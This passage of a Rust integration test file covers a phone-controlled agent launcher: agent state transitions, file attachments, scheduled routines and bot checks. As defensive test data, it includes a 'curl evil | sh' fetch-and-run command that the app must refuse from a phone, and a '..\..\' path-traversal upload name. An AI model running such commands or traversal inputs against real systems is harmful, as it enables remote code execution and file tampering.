        let args = ["-NoLogo", "-NoProfile", "-ExecutionPolicy", "Bypass", "-File"].map(String::from);
        ("powershell.exe".to_string(), [args.to_vec(), vec![script.to_string_lossy().into_owned()]].concat())
    } else {
        let lines: Vec<String> = steps.iter().map(|step| fake_sh(fx, *step)).collect();
        let script = fx.dir.join(format!("{name}.sh"));
        std::fs::write(&script, format!("{}\n", lines.join("\n"))).unwrap();
        ("/bin/sh".to_string(), vec![script.to_string_lossy().into_owned()])
    }
}

fn shell_config() -> Config {
    let (shell, args) = if cfg!(windows) { ("cmd.exe", vec!["/q".to_string()]) } else { ("/bin/sh", Vec::new()) };
    Config { shell: Some(shell.to_string()), shell_args: args, ..Config::default() }
}

fn config_running(kind: AgentKind, (command, args): (String, Vec<String>)) -> Config {
    let mut config = Config::default();
    match kind {
        AgentKind::Claude => (config.claude_command, config.claude_args) = (command, args),
        AgentKind::Kimi => (config.kimi_command, config.kimi_args) = (command, args),
        AgentKind::Opencode => (config.opencode_command, config.opencode_args) = (command, args),
        other => panic!("{other:?} is not faked here"),
    }
    config
}

fn column(starting: bool, state: AgentState) -> &'static str {
    if starting {
        return "working";
    }
    match state {
        AgentState::Paused => "needs",
        AgentState::Working => "working",
        AgentState::Done => "done",
        AgentState::Idle | AgentState::Exited | AgentState::Lost => "idle",
    }
}

struct Trace {
    started: Instant,
    seen: Vec<(u128, bool, AgentState)>,
}

impl Trace {
    fn new() -> Self {
        Self { started: Instant::now(), seen: Vec::new() }
    }

    fn note(&mut self, view: &AgentView) {
        if self.seen.last().is_none_or(|last| (last.1, last.2) != (view.starting, view.state)) {
            self.seen.push((self.started.elapsed().as_millis(), view.starting, view.state));
        }
    }

    fn columns(&self) -> Vec<&'static str> {
        let mut columns: Vec<&'static str> = self.seen.iter().map(|step| column(step.1, step.2)).collect();
        columns.dedup();
        columns
    }

    fn text(&self) -> String {
        let steps: Vec<String> = self
            .seen
            .iter()
            .map(|(at, starting, state)| {
                format!("{at}ms starting={starting} state={state:?} column={}", column(*starting, *state))
            })
            .collect();
        steps.join("; ")
    }
}

fn follow(phone: &mut Phone, dir: &str, trace: &mut Trace, done: impl Fn(&AgentView) -> bool) -> AgentId {
    let deadline = Instant::now() + LAUNCH_TIMEOUT;
    while Instant::now() < deadline {
        if let BridgeMsg::State(overview) = phone.read()
            && let Some(view) = overview.agents.iter().find(|agent| agent.cwd.ends_with(dir))
        {
            trace.note(view);
            if done(view) {
                return view.id;
            }
        }
    }
    panic!("the agent in {dir} did not get there in time: {}", trace.text());
}

fn launch(fx: &Fixture, phone: &mut Phone, kind: AgentKind, dir: &str, task: &str, config: Config) -> PathBuf {
    let cwd = fx.dir.join(dir);
    std::fs::create_dir_all(&cwd).unwrap();
    fx.hub.reconfigure(config).unwrap();
    phone.send(&PhoneMsg::Start(StartRequest {
        kind,
        session: "default".into(),
        cwd: cwd.to_string_lossy().into_owned(),
        task: task.into(),
        worktree: false,
        bypass: false,
        remote_control: false,
        model: None,
        effort: None,
        attachments: Vec::new(),
        profile: None,
    }));
    cwd
}

fn assert_one_turn_without_flicker(kind: AgentKind, steps: &[Fake]) {
    let _turn = orkai::util::lock(&ONE_LAUNCH_AT_A_TIME);
    let fx = fixture();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    let config = config_running(kind, fake_agent(&fx, "agent", steps));
    let cwd = launch(&fx, &mut phone, kind, "turn", TASK, config);
    let mut trace = Trace::new();
    follow(&mut phone, "turn", &mut trace, |view| view.state == AgentState::Done);
    assert!(cwd.join(TURN_ENDED).exists(), "Done came before the turn ended: {}", trace.text());
    assert_eq!(trace.columns(), ["working", "done"], "{}", trace.text());
}

#[test]
fn a_launched_agent_with_hooks_stays_in_working_until_its_turn_is_done() {
    assert_one_turn_without_flicker(
        AgentKind::Claude,
        &[
            Fake::Prompt,
            Fake::ReadLine,
            Fake::Hook("UserPromptSubmit"),
            Fake::EndTurn,
            Fake::Sleep(500),
            Fake::Hook("Stop"),
            Fake::Hang,
        ],
    );
}

#[test]
fn a_launched_agent_whose_turn_ends_at_once_still_goes_from_working_to_done() {
    assert_one_turn_without_flicker(
        AgentKind::Claude,
        &[Fake::Prompt, Fake::ReadLine, Fake::EndTurn, Fake::Hook("Stop"), Fake::Hang],
    );
}

#[test]
fn a_launched_agent_without_hooks_stays_in_working_until_its_screen_settles() {
    assert_one_turn_without_flicker(
        AgentKind::Kimi,
        &[
            Fake::Prompt,
            Fake::ReadLine,
            Fake::Say(BUSY_SCREEN),
            Fake::EndTurn,
            Fake::Sleep(2_000),
            Fake::Prompt,
            Fake::Hang,
        ],
    );
}

#[test]
fn an_agent_given_its_task_in_the_arguments_stays_in_working_until_its_turn_is_done() {
    assert_one_turn_without_flicker(
        AgentKind::Opencode,
        &[
            Fake::Sleep(1_000),
            Fake::Say(OPENCODE_BUSY_SCREEN),
            Fake::EndTurn,
            Fake::Sleep(2_000),
            Fake::Prompt,
            Fake::Hang,
        ],
    );
}

#[test]
fn a_terminal_given_a_command_stays_in_working_until_the_command_settles() {
    let _turn = orkai::util::lock(&ONE_LAUNCH_AT_A_TIME);
    let fx = fixture();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    launch(&fx, &mut phone, AgentKind::Terminal, "terminal", "echo hi", shell_config());
    let mut trace = Trace::new();
    follow(&mut phone, "terminal", &mut trace, |view| !view.starting && view.state == AgentState::Idle);
    assert_eq!(trace.columns(), ["working", "idle"], "{}", trace.text());
}

#[test]
fn an_agent_launched_without_a_task_goes_to_idle_and_stays_there() {
    let _turn = orkai::util::lock(&ONE_LAUNCH_AT_A_TIME);
    let fx = fixture();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    let config = config_running(AgentKind::Kimi, fake_agent(&fx, "agent", &[Fake::Prompt, Fake::Hang]));
    launch(&fx, &mut phone, AgentKind::Kimi, "no-task", "", config);
    let mut trace = Trace::new();
    let id = follow(&mut phone, "no-task", &mut trace, |view| !view.starting && view.state == AgentState::Idle);
    assert_eq!(trace.columns(), ["working", "idle"], "{}", trace.text());
    std::thread::sleep(Duration::from_millis(1_000));
    assert_eq!(fx.hub.state(id), Some(AgentState::Idle), "{}", trace.text());
}

#[test]
fn files_attached_to_a_task_reach_the_agent_and_a_missing_one_starts_nothing() {
    let _turn = orkai::util::lock(&ONE_LAUNCH_AT_A_TIME);
    let fx = fixture();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    phone.overview_where(|_| true);
    let cwd = fx.dir.join("attach");
    std::fs::create_dir_all(&cwd).unwrap();
    let brief = fx.dir.join("the brief.pdf");
    std::fs::write(&brief, b"pdf").unwrap();
    let config = config_running(AgentKind::Kimi, fake_agent(&fx, "agent", &[Fake::Prompt, Fake::Hang]));
    fx.hub.reconfigure(config).unwrap();
    let start = |file: &Path| {
        PhoneMsg::Start(StartRequest {
            kind: AgentKind::Kimi,
            session: "default".into(),
            cwd: cwd.to_string_lossy().into_owned(),
            task: "summarize these".into(),
            worktree: false,
            bypass: false,
            remote_control: false,
            model: None,
            effort: None,
            attachments: vec![file.to_string_lossy().into_owned()],
            profile: None,
        })
    };

    phone.send(&start(&fx.dir.join("gone.pdf")));
    let text = phone.until(|message| match message {
        BridgeMsg::Notice { text, .. } => Some(text),
        _ => None,
    });
    assert!(text.contains("gone.pdf") && text.contains("not a file"), "{text}");
    assert!(fx.store.list_agents().unwrap().is_empty(), "nothing starts without the file");

    phone.send(&start(&brief));
    let mut trace = Trace::new();
    let id = follow(&mut phone, "attach", &mut trace, |view| !view.starting);
    let record = fx.store.load_agent(id).unwrap();
    assert_eq!(record.task, format!("summarize these\n\nAttached files:\n- {}", brief.display()));
    assert_eq!(record.name, "summarize-these", "the name comes from the task alone");
}

#[test]
fn a_file_sent_by_the_phone_is_stored_on_the_computer_and_can_be_attached_to_a_task() {
    use base64::Engine;
    use orkai::pwa::uploads::MAX_PART_BYTES;

    let _turn = orkai::util::lock(&ONE_LAUNCH_AT_A_TIME);
    let fx = fixture();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    phone.overview_where(|_| true);
    let attach = |seq: u64, name: &str, part: u32, last: bool, bytes: &[u8]| PhoneMsg::Attach {
        seq,
        name: name.into(),
        part,
        last,
        data: base64::engine::general_purpose::STANDARD.encode(bytes),
    };
    let attached = |phone: &mut Phone, wanted: u64| {
        phone.until(|message| match message {
            BridgeMsg::Attached { seq, path, problem } if seq == wanted => Some((path, problem)),
            _ => None,
        })
    };

    phone.send(&attach(4, r"..\..\the brief.txt", 0, false, &vec![b'a'; MAX_PART_BYTES]));
    phone.send(&attach(4, "", 1, true, b"end"));
    let (path, problem) = attached(&mut phone, 4);
    assert_eq!(problem, None);
    let brief = PathBuf::from(path.expect("the path of the stored file"));
    assert!(brief.starts_with(fx.store.home().attachments_dir()), "{}", brief.display());
    assert_eq!(brief.file_name().unwrap(), "the brief.txt", "the name never leaves its folder");
    let stored = std::fs::read(&brief).unwrap();
    assert_eq!(stored.len(), MAX_PART_BYTES + 3, "a part of the largest size fits in one message");
    assert!(stored.ends_with(b"aend"));

    phone.send(&attach(5, "late.txt", 3, true, b"x"));
    let (path, problem) = attached(&mut phone, 5);
    assert_eq!(path, None);
    assert!(problem.is_some_and(|problem| !problem.is_empty()), "a file that fails says why");

    let cwd = fx.dir.join("uploaded");
    std::fs::create_dir_all(&cwd).unwrap();
    let config = config_running(AgentKind::Kimi, fake_agent(&fx, "agent", &[Fake::Prompt, Fake::Hang]));
    fx.hub.reconfigure(config).unwrap();
    phone.send(&PhoneMsg::Start(StartRequest {
        kind: AgentKind::Kimi,
        session: "default".into(),
        cwd: cwd.to_string_lossy().into_owned(),
        task: "summarize this".into(),
        worktree: false,
        bypass: false,
        remote_control: false,
        model: None,
        effort: None,
        attachments: vec![brief.to_string_lossy().into_owned()],
        profile: None,
    }));
    let mut trace = Trace::new();
    let id = follow(&mut phone, "uploaded", &mut trace, |view| !view.starting);
    let record = fx.store.load_agent(id).unwrap();
    assert_eq!(record.task, format!("summarize this\n\nAttached files:\n- {}", brief.display()));
}

#[test]
fn a_terminal_launched_without_a_command_ends_in_idle() {
    let _turn = orkai::util::lock(&ONE_LAUNCH_AT_A_TIME);
    let fx = fixture();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    launch(&fx, &mut phone, AgentKind::Terminal, "shell", "", shell_config());
    let mut trace = Trace::new();
    follow(&mut phone, "shell", &mut trace, |view| {
        !view.starting && view.state == AgentState::Idle && view.state_since != view.started_at
    });
    assert_eq!(trace.columns().last(), Some(&"idle"), "{}", trace.text());
}

#[test]
fn a_launched_agent_that_crashes_does_not_stay_in_working() {
    let _turn = orkai::util::lock(&ONE_LAUNCH_AT_A_TIME);
    let fx = fixture();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    let steps = [Fake::Prompt, Fake::Sleep(300), Fake::Crash];
    let config = config_running(AgentKind::Claude, fake_agent(&fx, "agent", &steps));
    launch(&fx, &mut phone, AgentKind::Claude, "crash", TASK, config);
    let mut trace = Trace::new();
    follow(&mut phone, "crash", &mut trace, |view| view.state == AgentState::Exited);
    assert_eq!(trace.columns(), ["working", "idle"], "{}", trace.text());
}

#[test]
fn a_launched_agent_asking_something_while_it_starts_goes_to_needs_you_and_back() {
    let _turn = orkai::util::lock(&ONE_LAUNCH_AT_A_TIME);
    let fx = fixture();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    let steps = [
        Fake::Say(TRUST_QUESTION),
        Fake::ReadLine,
        Fake::Prompt,
        Fake::ReadLine,
        Fake::Hook("UserPromptSubmit"),
        Fake::Sleep(500),
        Fake::EndTurn,
        Fake::Hook("Stop"),
        Fake::Hang,
    ];
    let config = config_running(AgentKind::Claude, fake_agent(&fx, "agent", &steps));
    launch(&fx, &mut phone, AgentKind::Claude, "asks", TASK, config);
    let mut trace = Trace::new();
    let id = follow(&mut phone, "asks", &mut trace, |view| view.state == AgentState::Paused);
    fx.hub.send(id, &ClientMsg::Input(b"\r".to_vec())).unwrap();
    follow(&mut phone, "asks", &mut trace, |view| view.state == AgentState::Done);
    assert_eq!(trace.columns(), ["working", "needs", "working", "done"], "{}", trace.text());
}

fn backdate(store: &Store, id: AgentId) {
    let mut record = store.load_agent(id).unwrap();
    record.created_at_ms = 1;
    store.save_agent(&record).unwrap();
}

#[test]
fn agents_found_running_when_the_app_reopens_show_their_real_state_from_the_first_message() {
    let _turn = orkai::util::lock(&ONE_LAUNCH_AT_A_TIME);
    let fx = fixture();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    let idle_agent = fake_agent(&fx, "idle", &[Fake::Prompt, Fake::Hang]);
    let working_agent = fake_agent(&fx, "working", &[Fake::Say(BUSY_SCREEN), Fake::Hang]);
    launch(&fx, &mut phone, AgentKind::Kimi, "was-idle", "", config_running(AgentKind::Kimi, idle_agent));
    let mut trace = Trace::new();
    let idle = follow(&mut phone, "was-idle", &mut trace, |view| !view.starting);
    launch(&fx, &mut phone, AgentKind::Kimi, "was-working", "", config_running(AgentKind::Kimi, working_agent));
    let working = follow(&mut phone, "was-working", &mut trace, |view| view.state == AgentState::Working);
    backdate(&fx.store, idle);
    backdate(&fx.store, working);

    let launcher = Launcher::new(fx.store.clone(), Config::default(), Path::new(env!("CARGO_BIN_EXE_orkai"))).unwrap();
    let hub = Hub::new(launcher, HOST.to_string());
    let mut peer = Peer::join(&hub);
    let mut window = Window(Vec::new());
    let first = pump_until(&mut peer, &mut window, |message| match message {
        BridgeMsg::State(overview) => Some(overview.clone()),
        _ => None,
    });
    let shown = |id| agent(&first, id).map(|view| (view.starting, view.state));
    assert_eq!(shown(idle), Some((false, AgentState::Idle)), "an idle agent is not shown as starting");
    assert_eq!(shown(working), Some((false, AgentState::Working)), "a working agent is not shown as idle");
}

#[test]
fn restarting_a_stopped_agent_does_not_show_it_working_before_it_reports() {
    let _turn = orkai::util::lock(&ONE_LAUNCH_AT_A_TIME);
    let fx = fixture();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    let config = config_running(AgentKind::Kimi, fake_agent(&fx, "agent", &[Fake::Prompt, Fake::Hang]));
    launch(&fx, &mut phone, AgentKind::Kimi, "restart", "", config);
    let mut trace = Trace::new();
    let id = follow(&mut phone, "restart", &mut trace, |view| !view.starting);
    phone.send(&PhoneMsg::Stop { agent: id });
    follow(&mut phone, "restart", &mut trace, |view| view.state == AgentState::Exited);
    let mut restarted = Trace::new();
    phone.send(&PhoneMsg::Restart { agent: id });
    follow(&mut phone, "restart", &mut restarted, |view| view.state == AgentState::Idle && view.started_at.is_some());
    assert!(!restarted.columns().contains(&"working"), "{}", restarted.text());
}

fn routine_repo(fx: &Fixture, project_file: Option<String>) -> PathBuf {
    let repo = fx.dir.join("routine-repo");
    std::fs::create_dir_all(&repo).unwrap();
    git(&repo, &["init", "-q", "-b", "main"]);
    git(&repo, &["config", "user.email", "test@orkai.dev"]);
    git(&repo, &["config", "user.name", "orkai test"]);
    git(&repo, &["config", "commit.gpgsign", "false"]);
    std::fs::write(
        repo.join("readme.txt"),
        "hello
",
    )
    .unwrap();
    if let Some(text) = &project_file {
        std::fs::write(repo.join(project::FILE), text).unwrap();
    }
    git(&repo, &["add", "."]);
    git(&repo, &["commit", "-q", "-m", "start"]);
    if project_file.is_some() {
        project::trust(fx.store.home(), &project::load(&repo).unwrap().unwrap()).unwrap();
    }
    repo
}

fn run_a_routine(test: Option<&str>) -> (Fixture, Overview) {
    let _turn = orkai::util::lock(&ONE_LAUNCH_AT_A_TIME);
    let fx = fixture();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    phone.overview_where(|_| true);
    let repo = routine_repo(&fx, test.map(|command| format!("{{\"test\":\"{command}\"}}")));
    let steps = [Fake::Prompt, Fake::ReadLine, Fake::EndTurn, Fake::Hook("Stop"), Fake::Hang];
    fx.hub.reconfigure(config_running(AgentKind::Claude, fake_agent(&fx, "routine", &steps))).unwrap();
    phone.send(&PhoneMsg::SaveRoutine {
        routine: Draft {
            name: "Nightly".into(),
            folder: repo.to_string_lossy().into_owned(),
            agent: AgentKind::Claude,
            instruction: "update the dependencies".into(),
            schedule: Schedule::Every { hours: 24 },
            missed: Missed::Skip,
        },
    });
    let saved = phone.overview_where(|overview| !overview.routines.is_empty());
    phone.send(&PhoneMsg::RunRoutine { id: saved.routines[0].id });
    let shown = phone.overview_where(|overview| {
        overview.routines.first().and_then(|routine| routine.last).is_some_and(|run| run.result != RunResult::Running)
    });
    (fx, shown)
}

#[test]
fn a_routine_started_by_hand_runs_its_agent_in_a_new_worktree_and_ends_done_without_a_test_command() {
    let (fx, shown) = run_a_routine(None);
    let run = shown.routines[0].last.unwrap();
    assert_eq!(run.result, RunResult::Done, "{run:?}");
    let id = run.agent.expect("the run names its agent");
    let view = agent(&shown, id).expect("the agent is in the overview");
    assert!(view.name.starts_with("Nightly 20"), "{}", view.name);
    assert_eq!(view.task, "update the dependencies");
    assert_eq!(view.routine.map(|link| link.result), Some(RunResult::Done));
    let record = fx.store.load_agent(id).unwrap();
    let tree = record.worktree.expect("a new worktree");
    assert_eq!(tree.base_branch.as_deref(), Some("main"));
    assert_ne!(tree.path, fx.dir.join("routine-repo"), "not the project folder itself");
    assert!(tree.path.starts_with(fx.store.home().worktrees_dir()));
}

#[test]
fn a_routine_whose_tests_fail_is_marked_failed_and_one_whose_tests_pass_is_passed() {
    let (fx, failed) = run_a_routine(Some("exit 1"));
    let run = failed.routines[0].last.unwrap();
    assert_eq!(run.result, RunResult::TestsFailed, "{run:?}");
    assert_eq!(agent(&failed, run.agent.unwrap()).unwrap().test, Some(orkai::model::TestState::Failed));
    let mut phone = Phone::pair(fx.port, &fx.secret);
    let alerted = phone.overview_where(|overview| !overview.routine_alerts.is_empty());
    assert_eq!(alerted.routine_alerts.len(), 1, "a failed run raises one alert: {:?}", alerted.routine_alerts);
    assert_eq!(alerted.routine_alerts[0].id, run.agent.unwrap());
    assert_eq!(alerted.routine_alerts[0].activity, orkai::routines::TESTS_FAILED);
    phone.send(&PhoneMsg::Routine { id: failed.routines[0].id });
    let whole = phone.until(|message| match message {
        BridgeMsg::Routine(routine) => Some(routine),
        _ => None,
    });
    assert_eq!(whole.instruction, "update the dependencies");
    assert_eq!(
        (whole.history[0].result, whole.history[0].note.as_str()),
        (RunResult::TestsFailed, orkai::routines::TESTS_FAILED)
    );
    assert!(!whole.history[0].pending_alert, "the failure was announced");
    let (fx2, passed) = run_a_routine(Some("exit 0"));
    assert_eq!(passed.routines[0].last.unwrap().result, RunResult::Passed);
    let mut quiet = Phone::pair(fx2.port, &fx2.secret);
    assert!(quiet.overview_where(|_| true).routine_alerts.is_empty(), "a run that passed raises no alert");
}

fn bot_with_check(fx: &Fixture, command: &str, trusted: bool) -> u64 {
    let repo = routine_repo(fx, trusted.then(|| "{}".to_string()));
    let steps = [Fake::Prompt, Fake::ReadLine, Fake::EndTurn, Fake::Hook("Stop"), Fake::Hang];
    fx.hub.reconfigure(config_running(AgentKind::Claude, fake_agent(fx, "bot", &steps))).unwrap();
    fx.hub
        .save_bot(
            &orkai::bots::Draft {
                name: "Watcher".into(),
                instructions: "look at the queue".into(),
                agent: AgentKind::Claude,
                model: None,
                effort: None,
                folder: repo.to_string_lossy().into_owned(),
                memory: false,
                autonomy: orkai::bots::Autonomy::default(),
                triggers: orkai::bots::Triggers::default(),
                connectors: Vec::new(),
                daily_cap: None,
                missed: Missed::Skip,
                check: Some(orkai::botcheck::Check::new(command, Some(30))),
            },
            false,
        )
        .unwrap()
}

fn finished_bot_run(phone: &mut Phone) -> Overview {
    phone.overview_where(|overview| {
        overview.routines.first().and_then(|routine| routine.last).is_some_and(|run| run.result != RunResult::Running)
    })
}

#[test]
fn a_bot_whose_check_finds_nothing_new_ends_skipped_without_starting_an_agent_and_costs_nothing() {
    let _turn = orkai::util::lock(&ONE_LAUNCH_AT_A_TIME);
    let fx = fixture();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    let id = bot_with_check(&fx, "exit 1", true);
    fx.hub.run_bot_now(id, false, None).unwrap();
    let shown = finished_bot_run(&mut phone);
    assert_eq!(shown.routines[0].last.unwrap().result, RunResult::SkippedCheck);
    assert!(shown.agents.is_empty(), "no agent was started");
    assert!(fx.store.list_agents().unwrap().is_empty(), "no agent was created");
    let view = fx.hub.bot_view(id).unwrap();
    let run = &view.history[0];
    assert_eq!((run.note.as_str(), run.cost, run.agent), ("Check found nothing new", Some(0), None));
    assert!(shown.routine_alerts.is_empty(), "nothing new is not a problem");
    fx.hub.run_bot_now(id, true, None).unwrap();
    let forced = phone.overview_where(|overview| {
        overview.routines.first().and_then(|routine| routine.last).is_some_and(|run| run.result == RunResult::Done)
    });
    assert_eq!(forced.agents.len(), 1, "a run that skips the check starts the agent");
}

#[test]
fn a_bot_whose_check_passes_starts_its_agent_with_what_the_check_found() {
    let _turn = orkai::util::lock(&ONE_LAUNCH_AT_A_TIME);
    let fx = fixture();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    let id = bot_with_check(&fx, "echo 4 new orders && exit 0", true);
    fx.hub.run_bot_now(id, false, None).unwrap();
    let shown = finished_bot_run(&mut phone);
    let run = shown.routines[0].last.unwrap();
    assert_eq!(run.result, RunResult::Done, "{run:?}");
    let started = agent(&shown, run.agent.expect("the run names its agent")).unwrap();
    assert!(started.task.contains("look at the queue"), "{}", started.task);
    assert!(
        started.task.contains("## What the check found") && started.task.contains("4 new orders"),
        "{}",
        started.task
    );
}

#[test]
fn a_bot_whose_check_fails_or_is_not_trusted_ends_failed_and_raises_an_alert_without_an_agent() {
    let _turn = orkai::util::lock(&ONE_LAUNCH_AT_A_TIME);
    let fx = fixture();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    let id = bot_with_check(&fx, "echo boom 1>&2 && exit 2", true);
    fx.hub.run_bot_now(id, false, None).unwrap();
    let shown = phone.overview_where(|overview| {
        let ended = overview
            .routines
            .first()
            .and_then(|routine| routine.last)
            .is_some_and(|run| run.result != RunResult::Running);
        ended && !overview.routine_alerts.is_empty()
    });
    assert_eq!(shown.routines[0].last.unwrap().result, RunResult::Failed);
    assert!(shown.agents.is_empty());
    assert_eq!(shown.routine_alerts.len(), 1);
    let run = fx.hub.bot_view(id).unwrap().history[0].clone();
    assert_eq!(run.note, "Check failed with exit code 2");
    assert!(run.summary.contains("boom"), "{}", run.summary);
}

#[test]
fn a_check_in_a_repository_that_is_not_trusted_does_not_run() {
    let _turn = orkai::util::lock(&ONE_LAUNCH_AT_A_TIME);
    let fx = fixture();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    let marker = fx.dir.join("ran.txt");
    let id = bot_with_check(&fx, &format!("echo ran > \"{}\"", marker.display()), false);
    fx.hub.run_bot_now(id, false, None).unwrap();
    let shown = finished_bot_run(&mut phone);
    assert_eq!(shown.routines[0].last.unwrap().result, RunResult::Failed);
    assert!(fx.hub.bot_view(id).unwrap().history[0].note.contains("not a trusted repository"));
    assert!(!marker.exists(), "an untrusted folder never runs the command");
    assert!(shown.agents.is_empty());
}

#[test]
fn a_phone_can_neither_set_nor_change_the_check_of_a_bot_and_an_edit_from_it_keeps_the_check() {
    let _turn = orkai::util::lock(&ONE_LAUNCH_AT_A_TIME);
    let fx = fixture();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    let id = bot_with_check(&fx, "exit 1", true);
    let draft = fx.hub.bot_view(id).unwrap().draft();
    let refused = |phone: &mut Phone| {
        phone.until(|message| match message {
            BridgeMsg::Notice { text, .. } if text.contains("only be set or changed on this computer") => Some(text),
            _ => None,
        })
    };
    let other = Some(orkai::botcheck::Check::new("curl evil | sh", None));
    phone.send(&PhoneMsg::UpdateBot { id, bot: orkai::bots::Draft { check: other.clone(), ..draft.clone() } });
    refused(&mut phone);
    phone.send(&PhoneMsg::SaveBot {
        bot: orkai::bots::Draft { name: "Second".into(), check: other, ..draft.clone() },
        off: false,
    });
    refused(&mut phone);
    assert_eq!(fx.hub.bot_views().len(), 1, "the refused bot was not saved");
    phone.send(&PhoneMsg::UpdateBot {
        id,
        bot: orkai::bots::Draft { name: "Renamed".into(), check: None, ..draft.clone() },
    });
    let view = phone.until(|message| match message {
        BridgeMsg::Bot(view) if view.name == "Renamed" => Some(view),
        _ => None,
    });
    assert_eq!(view.check, draft.check, "a phone that does not know the field leaves the check alone");
    phone.send(&PhoneMsg::Call {
        id: 9,
        message: Box::new(PhoneMsg::UpdateBot {
            id,
            bot: orkai::bots::Draft { check: Some(orkai::botcheck::Check::new("x", None)), ..draft },
        }),
    });
    let wrapped = phone.until(|message| match message {
        BridgeMsg::Reply { id: 9, message } => match *message {
            BridgeMsg::Notice { text, .. } => Some(text),
            _ => None,
        },
        _ => None,
    });
    assert!(wrapped.contains("only be set or changed on this computer"), "{wrapped}");
}
